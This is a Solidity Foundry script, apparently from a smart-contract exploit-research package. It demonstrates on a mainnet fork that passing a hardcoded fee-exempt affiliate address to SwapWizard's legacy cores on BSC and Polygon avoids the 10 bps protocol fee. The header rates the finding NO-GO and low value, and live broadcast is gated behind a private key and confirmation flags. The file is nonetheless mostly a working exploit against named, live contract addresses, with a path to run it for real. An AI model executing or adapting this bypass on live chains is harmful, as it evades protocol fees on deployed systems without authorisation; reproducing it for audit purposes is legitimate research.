// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

/// Minimal no-dependency cheatcode interface (no forge-std vendored).
interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envUint(string calldata name) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function addr(uint256 privateKey) external view returns (address);
    function createSelectFork(string calldata urlOrAlias) external returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function startPrank(address sender) external;
    function stopPrank() external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function snapshotState() external returns (uint256);
    function revertToState(uint256 snapshotId) external returns (bool);
}

interface IERC20E {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IWrappedE is IERC20E {
    function deposit() external payable;
}

interface ISwapWizardCore {
    function quoteExactOut(
        address tokenIn,
        address tokenOut,
        uint256 amountOut,
        uint256 dexIdx,
        address affiliateCode
    ) external returns (uint256 amountIn, bytes memory execData);

    function swapExactOut(
        address tokenIn,
        address tokenOut,
        uint256 amountOut,
        uint256 slippageBps,
        uint256 deadline,
        uint256 dexIdx,
        bytes calldata execData,
        address affiliateCode
    ) external payable returns (uint256 amountInSpent);

    function treasuryFeeBps() external view returns (uint16);
    function affiliates(address) external view returns (uint16, uint16, bool);
}

/// EX-239 — SwapWizard legacy v3 core exactOut zero-fee affiliate bypass (BSC / Polygon).
///
/// VERDICT: NO-GO (category no_go). The legacy cores are live and the bypass is fork-proven
/// at fresh pins (BSC 142278764, Polygon 99925746): a caller passing fee-exempt affiliate
/// 0x1EF0.../0x4bcb... avoids the 10 bps protocol fee on their own exact-output swap.
/// This is NOT value extraction: no victim/protocol balance is transferred, the caller still
/// pays AMM price impact/fees and can only avoid up to 10 bps of their own swap input. At the
/// $500 wallet budget the maximum fee saving is ~$0.50 (<$5); reaching $5 fee saving needs
/// >=$5,000 notional (>$500 budget) and still has $0 net profit. This package is supplied so
/// the path is auditable/reproducible; broadcast is double-gated and discouraged.
///
/// Env: DRY_RUN (default 1), PRIVATE_KEY (broadcast only), RPC_URL (used by forge script),
///      AMOUNT_OUT (optional raw asset units), CONFIRM_BROADCAST / ACKNOWLEDGE_NO_GO (run.sh).
/// DRY_RUN=1 selects a local fork of RPC_URL, funds a prank actor, and simulates honest vs
/// bypass swaps with identical snapshot state; no key is read and no transaction persists.
contract EX239FeeBypass {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant FEE_EXEMPT = 0x1EF0573871C5E074C7b17cB562A40576987A867F;
    address constant FEE_EXEMPT_BSC2 = 0x4BcB390B3306d31B8a7820b65D130c94e6E09A91;

    // BSC (chain id 56)
    address constant BSC_OLD_CORE = 0x22E51c8090086502227a66D2A2E1335D7A5B1aEC;
    address constant BSC_WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant BSC_USDT = 0x55d398326f99059fF775485246999027B3197955;

    // Polygon (chain id 137)
    address constant POLY_OLD_CORE = 0xc1409502815C4274e2e4F0c5EE3a32d0ce76f2c9;
    address constant POLY_WPOL = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address constant POLY_USDC = 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359;

    uint16 constant SLIPPAGE_BPS = 50;

    event FeeBypassRun(
        address indexed actor,
        uint256 indexed chainId,
        address oldCore,
        address tokenIn,
        address tokenOut,
        uint256 amountOut,
        uint256 quotedIn,
        uint256 honestSpent,
        uint256 bypassSpent,
        uint256 feeSaved,
        uint256 receivedOut,
        bool dryRun
    );

    receive() external payable {}

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        address actor;

        if (dryRun) {
            require(vm.envOr("PRIVATE_KEY", uint256(0)) == 0, "DRY_RUN=1: do not set PRIVATE_KEY");
            vm.createSelectFork(vm.envString("RPC_URL"));
            actor = 0x000000000000000000000000000000000000bEEF;
            uint256 fund = 100_000 ether;
            vm.deal(actor, fund);
            vm.startPrank(actor);
            _run(actor, true);
            vm.stopPrank();
        } else {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            require(pk != 0, "PRIVATE_KEY required");
            actor = vm.addr(pk);
            vm.startBroadcast(pk);
            _run(actor, false);
            vm.stopBroadcast();
        }
    }

    function _run(address actor, bool dryRun) internal {
        uint256 chainId = block.chainid;
        address oldCore;
        address tokenIn;
        address tokenOut;
        uint256 defaultOut;

        if (chainId == 56) {
            oldCore = BSC_OLD_CORE;
            tokenIn = BSC_WBNB;
            tokenOut = BSC_USDT;
            defaultOut = 1000e18;
        } else if (chainId == 137) {
            oldCore = POLY_OLD_CORE;
            tokenIn = POLY_WPOL;
            tokenOut = POLY_USDC;
            defaultOut = 1000e6;
        } else {
            revert("ABORT: unsupported chain id (expected 56 BSC or 137 Polygon)");
        }

        uint256 amountOut = vm.envOr("AMOUNT_OUT", defaultOut);
        require(amountOut > 0, "AMOUNT_OUT must be > 0");

        (uint16 ourFee, uint16 theirFee, bool exists) = ISwapWizardCore(oldCore).affiliates(FEE_EXEMPT);
        require(exists && ourFee == 0 && theirFee == 0, "ABORT: fee-exempt affiliate not registered as (0,0,true)");
        require(ISwapWizardCore(oldCore).treasuryFeeBps() == 10, "ABORT: unexpected treasuryFeeBps");

        if (dryRun) {
            IWrappedE(tokenIn).deposit{value: 50_000 ether}();
        }

        (uint256 quotedIn, bytes memory routeData) = ISwapWizardCore(oldCore).quoteExactOut(
            tokenIn, tokenOut, amountOut, 0, address(0)
        );
        require(quotedIn > 0 && routeData.length > 0, "quote failed");
        uint256 rate = (quotedIn * 1e18) / amountOut;
        bytes memory execData = abi.encode(rate, routeData);

        IERC20E(tokenIn).approve(oldCore, type(uint256).max);

        if (dryRun) {
            uint256 snap = vm.snapshotState();
            uint256 inBeforeHonest = IERC20E(tokenIn).balanceOf(actor);
            uint256 outBeforeHonest = IERC20E(tokenOut).balanceOf(actor);
            uint256 reportedHonest = ISwapWizardCore(oldCore).swapExactOut(
                tokenIn, tokenOut, amountOut, SLIPPAGE_BPS, block.timestamp + 1, 0, execData, address(0)
            );
            uint256 honestSpent = inBeforeHonest - IERC20E(tokenIn).balanceOf(actor);
            uint256 honestOut = IERC20E(tokenOut).balanceOf(actor) - outBeforeHonest;
            require(reportedHonest == honestSpent && honestOut == amountOut, "honest control mismatch");

            vm.revertToState(snap);

            uint256 inBeforeBypass = IERC20E(tokenIn).balanceOf(actor);
            uint256 outBeforeBypass = IERC20E(tokenOut).balanceOf(actor);
            uint256 reportedBypass = ISwapWizardCore(oldCore).swapExactOut(
                tokenIn, tokenOut, amountOut, SLIPPAGE_BPS, block.timestamp + 1, 0, execData, FEE_EXEMPT
            );
            uint256 bypassSpent = inBeforeBypass - IERC20E(tokenIn).balanceOf(actor);
            uint256 bypassOut = IERC20E(tokenOut).balanceOf(actor) - outBeforeBypass;
            require(reportedBypass == bypassSpent && bypassOut == amountOut, "bypass mismatch");
            require(bypassSpent < honestSpent, "no fee saved");

            emit FeeBypassRun(
                actor, chainId, oldCore, tokenIn, tokenOut, amountOut, quotedIn,
                honestSpent, bypassSpent, honestSpent - bypassSpent, bypassOut, true
            );
        } else {
            uint256 inBefore = IERC20E(tokenIn).balanceOf(actor);
            require(inBefore > quotedIn, "ABORT: signer tokenIn balance <= quoted input");
            uint256 outBefore = IERC20E(tokenOut).balanceOf(actor);
            uint256 spent = ISwapWizardCore(oldCore).swapExactOut(
                tokenIn, tokenOut, amountOut, SLIPPAGE_BPS, block.timestamp + 1, 0, execData, FEE_EXEMPT
            );
            uint256 received = IERC20E(tokenOut).balanceOf(actor) - outBefore;
            emit FeeBypassRun(
                actor, chainId, oldCore, tokenIn, tokenOut, amountOut, quotedIn,
                quotedIn, spent, quotedIn - spent, received, false
            );
        }
    }
}
